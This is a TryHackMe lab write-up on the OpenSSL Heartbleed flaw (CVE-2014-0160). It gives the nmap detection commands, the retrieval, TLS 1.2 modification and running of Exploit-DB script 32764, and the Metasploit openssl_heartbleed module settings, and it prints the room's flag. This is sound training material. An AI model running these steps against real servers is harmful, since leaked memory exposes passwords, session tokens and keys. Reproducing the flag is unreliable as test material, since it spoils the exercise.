# Heartbleed Vulnerability (CVE-2014-0160)


![alt text](https://i.imgur.com/TVZNbHz.png)



I completed the **Heartbleed** room on TryHackMe to understand how a flaw in OpenSSL's TLS Heartbeat extension could expose sensitive server memory.

This lab gave me practical experience with Nmap, SearchSploit, Python exploit analysis, and Metasploit.

## What is Heartbleed?

Heartbleed (CVE-2014-0160) is an information disclosure vulnerability in certain versions of OpenSSL.

The TLS Heartbeat extension is designed to check whether a connection is still alive. A client sends a message, and the server responds with the same data.

The problem was that vulnerable OpenSSL versions did not properly validate the length declared in a Heartbeat request.

An attacker could claim that the payload was much larger than the data actually supplied. The server could then return extra data from its memory.

**In simple words:** The server was tricked into sharing memory that it was never supposed to reveal.

This is an **Out-of-Bounds Read** vulnerability. It can expose sensitive information such as passwords, session tokens, and other data present in memory.

## Lab Environment

| Item          | Details             |
| ------------- | ------------------- |
| Platform      | TryHackMe           |
| Room          | Heartbleed          |
| Target        | `10.113.117.40`     |
| Attacker      | TryHackMe AttackBox |
| Vulnerability | CVE-2014-0160       |
| Target Port   | 443/TCP             |

*Note: The target IP was specific to my lab session.*

## 1. Reconnaissance

I started with a full port scan and service detection:

```bash
nmap -sV -sC -p- 10.113.117.40
```

The scan identified several open ports. HTTPS on port 443 became my main focus.

```text
22/tcp     open  ssh
111/tcp    open  rpcbind
443/tcp    open  ssl/http nginx 1.15.7
50741/tcp  open  status
```

## 2. Vulnerability Detection

Next, I used Nmap's Heartbleed script:

```bash
nmap -p 443 --script ssl-heartbleed 10.113.117.40
```

The result reported:

```text
VULNERABLE:
  The Heartbleed Bug is a serious vulnerability
  in the OpenSSL library.
  CVE-2014-0160
```

This indicated that the target was vulnerable to Heartbleed.

## 3. Finding the Exploit

I searched Exploit-DB using SearchSploit:

```bash
searchsploit heartbleed
```

I selected an exploit and checked its location:

```bash
searchsploit -p 32764
```

The exploit was written for Python 2, so I used the AttackBox's Python 2 interpreter.

Instead of modifying the original file, I made a separate copy:

```bash
cp /opt/exploitdb/exploits/multiple/remote/32764.py /tmp/hb.py
```

The original script tried multiple SSL/TLS versions. For this lab, I adjusted it to use TLS 1.2.

```bash
sed -i "/version.append/d; /version = \[\]/a version.append(['TLS 1.2','03 03'])" /tmp/hb.py
```

## 4. Running the Exploit

I executed the modified script:

```bash
python2 /tmp/hb.py 10.113.117.40
```

The important output was:

```text
WARNING: server returned more data than it should
- server is vulnerable!
```

To save the output for later inspection:

```bash
python2 /tmp/hb.py 10.113.117.40 2>&1 | tee /tmp/heartbleed.txt
```

I then searched the output for the relevant data:

```bash
grep -nE 'WARNING|received heartbeat|THM|received message' /tmp/heartbleed.txt
```

The flag was split across two lines in the output, so I reconstructed it:

```text
THM{sSl-Is-BaD}
```

### Running a Script with `./`

A Python script can also be executed directly using `./` if it has executable permission and a valid shebang.

For my copied script:

```bash
sed -i '1c#!/usr/bin/env python2' /tmp/hb.py
chmod +x /tmp/hb.py
./hb.py 10.113.117.40
```

This tells the system to execute the script using Python 2.

## 5. Metasploit Alternative

The same vulnerability can also be checked using Metasploit. Its scanner module makes the process simpler.

Start Metasploit:

```bash
msfconsole
```

Find and select the module:

```text
search heartbleed
use auxiliary/scanner/ssl/openssl_heartbleed
```

Check the available options:

```text
show options
```

Configure the target:

```text
set RHOSTS 10.113.117.40
set RPORT 443
run
```

The module can test whether the target is vulnerable and attempt to retrieve exposed memory data.

*I used the SearchSploit Python exploit in this lab. Metasploit is documented here as an alternative approach.*

## What I Learned

This lab helped me understand:

- How Nmap can identify a known vulnerability using NSE scripts.
- How to search for exploits using SearchSploit.
- How to inspect and modify an existing Python exploit.
- Why the TLS Heartbeat payload length matters.
- How an Out-of-Bounds Read can expose sensitive memory.
- How to execute scripts using both `python2` and `./`.
- How Metasploit can automate vulnerability testing.

## Completion

\<details>
\<summary>My TryHackMe achievement\</summary>

- **Room:** Heartbleed
- **Score:** 30 points
- **Task 1 Rank:** #1
- **Task 2 Rank:** #1
- **Overall Rank:** #6

These rankings reflect my position at the time I completed the room.

**Flag:** `THM{sSl-Is-BaD}`

\</details>

## References

- [TryHackMe: Heartbleed](https://tryhackme.com/)
- [NVD: CVE-2014-0160](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)
- [Exploit-DB](https://www.exploit-db.com/)
- [OpenSSL Security Advisory](https://www.openssl.org/news/secadv/20140407.txt)

---

*Another step forward in my journey to understand vulnerabilities beyond just running tools. The real learning starts when you understand what happens behind the command.*
